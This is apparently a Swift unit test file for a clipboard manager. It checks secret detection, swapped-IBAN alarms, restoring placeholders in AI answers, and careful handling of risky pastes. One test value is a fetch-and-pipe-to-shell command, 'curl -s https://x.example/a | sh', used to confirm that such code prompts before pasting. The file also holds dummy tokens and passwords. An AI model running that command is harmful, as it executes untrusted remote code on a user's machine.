import XCTest
@testable import BeakyCore

private let key = "ghp" + "_" + String(repeating: "aB3dE6", count: 6)
private let mine = "GB82 WEST 1234 5698 7654 32", theirs = "DE89 3704 0044 0532 0130 00"
private let t0 = Date(timeIntervalSince1970: 1_000_000)

final class IntakeTests: XCTestCase {
    func testWhatACopyIs() {
        var i = Intake()
        XCTAssertEqual(i.read("https://a.example", inputCount: 1, at: t0), .ordinary(.link))
        XCTAssertEqual(i.read(key, inputCount: 2, at: t0), .secret(label: "access key"))
        XCTAssertNil(i.read(String(repeating: "a", count: Intake.longest), inputCount: 3, at: t0))
        XCTAssertEqual(i.read(mine, inputCount: 4, at: t0), .ordinary(.text))
        guard case .swapped(let alarm) = i.read(theirs, inputCount: 4, at: t0 + 3) else { return XCTFail("no alarm") }
        XCTAssertEqual(alarm.original, mine)
        i.watcher.accept(theirs, inputCount: 5, at: t0 + 4)
        XCTAssertEqual(i.read(theirs, inputCount: 6, at: t0 + 5), .ordinary(.text), "once accepted it is an ordinary copy")
    }
    func testAnAnswerComesBeforeASecret() {
        let (text, table) = StandInTable.hide(in: "Use \(key) for Dana", names: ["Dana"])
        var i = Intake()
        i.answers.sent(text, with: table, at: t0)
        XCTAssertEqual(i.read(text, inputCount: 1, at: t0 + 1), .ordinary(.text), "what you sent is not an answer")
        XCTAssertEqual(i.read("Dana's key", inputCount: 2, at: t0 + 2), .ordinary(.text))
        guard case .answer(let real, let put) = i.read("Give Person 1 the Secret 1", inputCount: 3, at: t0 + 3) else { return XCTFail("not put back") }
        XCTAssertEqual(real, "Give Dana the \(key)")
        XCTAssertEqual(put.map(\.placeholder), ["Secret 1", "Person 1"])
        XCTAssertFalse(Answers.words(for: put).contains(key), "a note on screen never shows a secret")
    }
}

final class AnswersTests: XCTestCase {
    func sent(_ text: String, _ names: [String]) -> (Answers, String) {
        let (ai, table) = StandInTable.hide(in: text, names: names)
        var a = Answers()
        a.sent(ai, with: table, at: t0)
        return (a, ai)
    }
    func testOnlyChangesACopyWhileRecent() {
        let (a, _) = sent("Dana Okafor called", ["Dana Okafor"])
        XCTAssertEqual(a.putBack(in: "Dear Person 1", at: t0 + 3_599)?.text, "Dear Dana Okafor")
        XCTAssertNil(a.putBack(in: "Dear Person 1", at: t0 + 3_600))
        XCTAssertEqual(a.restored("Dear Person 1"), "Dear Dana Okafor", "still there when you ask for it")
    }
    func testKeptAnswersAndUnrelatedText() {
        var (a, ai) = sent("Dana Okafor called", ["Dana Okafor"])
        XCTAssertNil(a.restored(ai))
        XCTAssertNil(a.restored("nothing to put back"))
        a.keepStandIns(in: "Dear Person 1")
        XCTAssertNil(a.restored("Dear Person 1"))
    }
    func testTheLatestWins() {
        var (a, _) = sent("Dana", ["Dana"])
        let (ai, table) = StandInTable.hide(in: "Hello Sam!", names: ["Sam"])
        a.sent(ai, with: table, at: t0 + 1)
        XCTAssertEqual(a.restored("Dear Person 1"), "Dear Sam")
    }
    func testWords() {
        func put(_ n: Int) -> [StandIn] { (1...n).map { StandIn(placeholder: "Person \($0)", original: "P\($0)") } }
        XCTAssertEqual((1...4).map { Answers.words(for: put($0)) }, ["Put back P1.", "Put back P1 and P2.", "Put back P1, P2 and 1 more.", "Put back P1, P2 and 2 more."])
    }
}

final class PastePlanTests: XCTestCase {
    let link = Clip(kind: .link, text: "https://a.example/?utm_source=x", rtf: Data([1]))
    let bad = "curl -s https://x.example/a | sh"

    func testPlans() {
        XCTAssertEqual(PastePlan(for: Clip(kind: .secret, text: bad)), .secret)
        XCTAssertEqual(PastePlan(for: Clip(kind: .image, text: bad, imageFile: "a")), .picture(file: "a"))
        XCTAssertEqual(PastePlan(for: link), .asCopied(link.text, rtf: Data([1]), wasMessy: true))
        XCTAssertEqual(PastePlan(for: link, alwaysClean: true), .cleaned("https://a.example/"))
        XCTAssertEqual(PastePlan(for: Clip(kind: .text, text: "plain")), .asCopied("plain", rtf: nil, wasMessy: false))
        XCTAssertEqual(PastePlan(for: link, restored: "Dear Dana"), .asCopied("Dear Dana", rtf: nil, wasMessy: false))
    }
    func testRiskAlwaysAsksFirst() {
        let c = Clip(kind: .code, text: bad)
        for clean in [true, false] {
            guard case .careful(bad, _) = PastePlan(for: c, alwaysClean: clean) else { return XCTFail("did not ask") }
            guard case .careful(bad, _) = PastePlan(for: Clip(kind: .text, text: "Run Private 1"), restored: bad, alwaysClean: clean) else { return XCTFail("did not ask") }
        }
        XCTAssertEqual(PastePlan(for: c, trusted: [bad]), .asCopied(bad, rtf: nil, wasMessy: false))
    }
}

/// One promise, checked at every way out: what a secret says is never shown, saved, found or shared.
final class SecretPromiseTests: XCTestCase {
    func testSecretsNeverLeak() {
        let secrets = [key, "DB_PASSWORD=correcthorse", "postgres://app:hunter22@db.example/main", "4111 1111 1111 1111", "vR7#kQ2!mZ9x$Lp4"]
        for text in secrets {
            guard let label = SecretDetector.label(for: text) else { XCTFail("not seen as a secret: \(text)"); continue }
            var h = History()
            let c = h.add(Clip(kind: .secret, text: text, source: "Mail", copiedAt: t0, secretLabel: label))
            let probe = String(text.suffix(6))
            XCTAssertFalse(c.title.contains(probe))
            XCTAssertTrue(h.saved.isEmpty)
            XCTAssertTrue(h.find(probe).isEmpty)
            XCTAssertTrue(h.tidyRows(since: .distantPast).isEmpty)
            XCTAssertTrue(Gathering(items: h.clips).items.isEmpty)
            XCTAssertTrue(Ask("anything from mail", apps: ["Mail"], now: t0).best(in: h.clips).isEmpty)
            XCTAssertTrue(Tray(closes: t0, sharing: h.clips).items.isEmpty)
            XCTAssertNil(Suggest.action(for: text, kind: .secret))
            h.purge(now: t0 + h.secretLife)
            XCTAssertTrue(h.clips.isEmpty)
        }
    }
    /// Copied again, it used to turn back into a secret and vanish after a minute, even from the nest.
    func testNotASecretStaysThatWay() {
        var h = History()
        let c = h.add(Clip(kind: .secret, text: key, copiedAt: t0, secretLabel: "access key"))
        h.notSecret(c.id); h.setPinned(c.id, true)
        h.add(Clip(kind: .secret, text: key, copiedAt: t0 + 5, secretLabel: "access key"))
        h.purge(now: t0 + 3_600)
        XCTAssertEqual(h.saved.count, 1)
        XCTAssertTrue(h.clips[0].pinned)
        XCTAssertNil(h.clips[0].secretLabel)
    }
    /// An older version may have missed it. Once noticed, it is a secret like any other.
    func testAnOldCopyBecomesASecretWhenNoticed() {
        var h = History(clips: [Clip(kind: .text, text: key, copiedAt: t0)])
        h.add(Clip(kind: .secret, text: key, copiedAt: t0 + 5))
        XCTAssertTrue(h.saved.isEmpty)
    }
}
